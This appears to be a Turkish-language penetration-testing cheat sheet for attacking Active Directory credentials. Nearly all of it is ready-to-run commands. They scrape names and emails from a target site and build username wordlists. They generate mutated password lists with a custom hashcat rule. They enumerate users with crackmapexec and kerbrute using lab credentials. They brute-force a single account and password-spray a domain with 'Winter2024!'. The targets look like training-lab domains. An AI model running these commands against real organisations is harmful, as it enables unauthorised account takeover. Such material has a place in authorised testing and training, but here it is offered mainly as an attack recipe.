# Kullanıcı Adı Kelime Listesi (Username Wordlist)

```bash
# Potansiyel kullanıcı adları
cewl https://target.com --email | cut -d@ -f1 > first_last-name.txt

# Geçerli kullanıcı adı kelime listesi oluşturucu
cat first_last-name.txt | sort -u | sed '/^$/d' > clean_names.txt
ruby username-anarchy -i clean_names.txt > users_wordlist
ruby username-anarchy -i clean_names.txt --select-format first.last > users_wordlist2
ruby username-anarchy -i clean_names.txt --select-format firstlast >> users_wordlist2
```

# E-posta Kelime Listesi (Email Wordlist)

```bash
# Potansiyel e-posta adresleri
cewl https://target.com --email -w emails.txt

# Domain son eki ekleme
ruby username-anarchy -i names.txt --select-format flast --suffix @warzone.oxsium.local > emails.txt
```

# Parola Oluşturucu (Password Generator)

```bash
# Temel kelime listesini oluştur --> first_last-name.txt

# Hashcat kuralı (rule) oluşturma
echo ':\nc\nC\nt\nl\nf\nr\np\n\nso0\nc so0\nC so0\nt so0\nl so0\nf so0\nr so0\np so0\n\nsa@\nc sa@\nC sa@\nt sa@\nl sa@\nf sa@\nr sa@\np sa@\n\nc sa@ so0\nC sa@ so0\nt sa@ so0\nl sa@ so0\nf sa@ so0\nr sa@ so0\np sa@ so0\n\nc so0 sa@\nC so0 sa@\nt so0 sa@\nl so0 sa@\nf so0 sa@\nr so0 sa@\np so0 sa@\n\n$!\n$@\n$! c\n$@ c\n$! C\n$@ C\n$! t\n$@ t\n$! l\n$@ l\n$! f\n$@ f\n$! r\n$@ r\n$! p\n$@ p\n\n$! so0\n$@ so0\n$! sa@\n$@ sa@\n\n$! c so0\n$! C so0\n$! t so0\n$! l so0\n$! f so0\n$! r so0\n$! p so0\n\n$@ c so0\n$@ C so0\n$@ t so0\n$@ l so0\n$@ f so0\n$@ r so0\n$@ p so0\n\n$! c sa@\n$! C sa@\n$! t sa@\n$! l sa@\n$! f sa@\n$! r sa@\n$! p sa@\n\n$@ c sa@\n$@ C sa@\n$@ t sa@\n$@ l sa@\n$@ f sa@\n$@ r sa@\n$@ p sa@\n\n$! so0 sa@\n$! sa@ so0\n$@ so0 sa@\n$@ sa@ so0\n\n$! c so0 sa@\n$! C so0 sa@\n$! t so0 sa@\n$! l so0 sa@\n$! f so0 sa@\n$! r so0 sa@\n$! p so0 sa@\n\n$@ c so0 sa@\n$@ C so0 sa@\n$@ t so0 sa@\n$@ l so0 sa@\n$@ f so0 sa@\n$@ r so0 sa@\n$@ p so0 sa@\n' > custom.rule

# İki parametrenin kombinasyonu
combinator base_word.txt base_word.txt > combined_2_raw.txt
echo 'c' > cap.rule
hashcat --stdout -r cap.rule combined_2_raw.txt >> combined_2_raw.txt
sort -u combined_2_raw.txt > combined_2.txt

# Üç parametrenin kombinasyonu
combinator base_word.txt base_word.txt > temp_2.txt
combinator temp_2.txt base_word.txt > combined_3_raw.txt
hashcat --stdout -r cap.rule combined_3_raw.txt >> combined_3_raw.txt
sort -u combined_3_raw.txt > combined_3.txt

# Kombinasyonları birleştirme
cat base_word.txt combined_3.txt combined_2.txt > all_combined.txt

# Tekil değerleri oluşturma
sort -u all_combined.txt > all_combined_uniq.txt

# Kurala göre ilk mutasyon kelime listesini oluşturma
hashcat -r custom.rule base_word.txt --stdout > mut1.txt

# Kurala göre ikinci mutasyon kelime listesini oluşturma
hashcat -r custom.rule combined_2.txt --stdout > mut2.txt

# Kurala göre üçüncü mutasyon kelime listesini oluşturma
hashcat -r custom.rule combined_3.txt --stdout > mut3.txt

# Mutasyon uygulanmış kelime listelerini oluşturma
hashcat -r custom.rule all_combined_uniq.txt --stdout > mut_final.txt

# Birleştirilmiş mutasyon listesini tekilleştirme
cat all_combined_uniq.txt combined_2.txt combined_3.txt base_word.txt mut1.txt mut2.txt mut3.txt mut_final.txt | sort -u > mut_password.list

# Nihai parola listesini oluşturma (8-20 karakter)
cat mut_password.list | awk 'length($0) >= 8 && length($0) <= 20' > final.list
```

# CME ile Kullanıcı Adı Keşfi (Username Enumeration)

```bash
sudo crackmapexec smb 172.16.7.3 -u 'ab920' -p 'weasal' --users | tee usernames.txt
cat usernames.txt | cut -d'\' -f2 | awk -F " " '{print $1}' | tee valid_users.txt
```

# Kerbrute

```bash
# Geçerli kullanıcı adlarını bulma
./kerbrute userenum --dc 192.168.0.239 -d warzone.oxsium.local /home/sako/Special-Tools/Active-Directory/username-anarchy/users_wordlist

/usr/local/bin/kerbrute userenum --dc 172.16.7.3 -d inlanefreight.local xato-net-10-million-usernames-dup.txt | grep "VALID USERNAME:" | awk '{print $NF}' > users.txt

# Parola Brute Force
./kerbrute bruteuser --dc 192.168.0.239 -d warzone.oxsium.local /usr/share/wordlists/rockyou.txt jkimmich

# Tüm kullanıcılar için Password Spraying
./kerbrute passwordspray --dc 192.168.0.239 -d warzone.oxsium.local valid_users.txt 'Winter2024!'
```
